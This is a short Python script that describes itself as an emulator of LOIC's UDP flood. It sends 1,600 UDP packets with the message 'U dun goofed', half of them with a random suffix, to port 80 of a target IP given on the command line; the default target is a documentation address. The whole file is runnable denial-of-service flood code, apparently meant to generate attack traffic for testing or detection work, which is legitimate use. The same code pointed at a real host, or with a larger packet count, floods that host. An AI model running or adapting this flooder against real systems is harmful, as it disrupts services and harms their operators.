#!/usr/bin/env python3
"""Source-faithful emulator of LOIC's UDP flood wire behaviour (NewEraCracker/LOIC XXPFlooder.cs):
a single source sends the configured message repeatedly to the target port. The default message
(txtData.Text) is "U dun goofed" (frmMain.Designer.cs). AllowRandom appends a random suffix; this
sends both the plain default and the random-suffix variant. Emulator, not the real Windows GUI tool."""
import socket, sys, random, string, time
V=sys.argv[1] if len(sys.argv)>1 else "203.0.113.2"; PORT=80
s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM)
MSG=b"U dun goofed"
def rnd(n): return "".join(random.choice(string.ascii_letters+string.digits) for _ in range(n)).encode()
n=1600
for i in range(n):
    buf=MSG+(rnd(random.randint(1,8)) if i%2 else b"")  # AllowRandom on half (XXPFlooder RandomString)
    try: s.sendto(buf,(V,PORT))
    except OSError: pass
    time.sleep(0.0002)
print("loic udp sent",n)
